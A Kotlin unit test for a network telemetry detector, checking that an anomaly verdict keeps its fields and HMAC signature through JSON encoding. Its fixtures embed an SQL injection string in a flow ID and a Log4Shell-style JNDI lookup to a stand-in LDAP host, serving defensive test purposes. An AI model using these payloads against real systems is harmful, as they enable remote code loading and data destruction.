package com.saki.telemetry.engine

import com.saki.telemetry.core.InMemoryHmacSigner
import com.saki.telemetry.core.SakCryptoVault
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

class SerializationRoundTripTest {

    private val json = Json { ignoreUnknownKeys = true }

    @Test
    fun flowAnomalyVerdict_jsonRoundTripPreservesFieldsAndVerifiesHmac() {
        val vault = SakCryptoVault(InMemoryHmacSigner())
        val detector = HeuristicFlowDetector(vault)
        val payload = FlowTelemetryPayload(
            flowId = "RT-1'; DROP TABLE x; --",
            sourceIp = "172.16.99.104",
            destinationIp = "10.0.1.25",
            destinationPort = 8443,
            protocol = "TCP",
            payloadBytes = "POST /rpc \${jndi:ldap://198.51.100.42:1389/Exploit}".toByteArray(),
            timestampEpochMs = 1_760_000_000_000L
        )
        val verdict = detector.evaluateFlowSync(payload).copy(
            iocArtifacts = listOf(
                IocArtifact("DESER_GADGET", "\${jndi:ldap://198.51.100.42:1389/Exploit}", "HIGH"),
                IocArtifact("EMBEDDED_IP", "198.51.100.42", "MEDIUM")
            )
        )

        val encoded = json.encodeToString(verdict)
        val decoded = json.decodeFromString<FlowAnomalyVerdict>(encoded)

        assertEquals(verdict, decoded)
        assertTrue(
            vault.verifyEvidence(
                decoded.canonicalSigningMaterial(),
                decoded.evidenceSignature,
                decoded.signingKeyAlias
            )
        )
    }
}
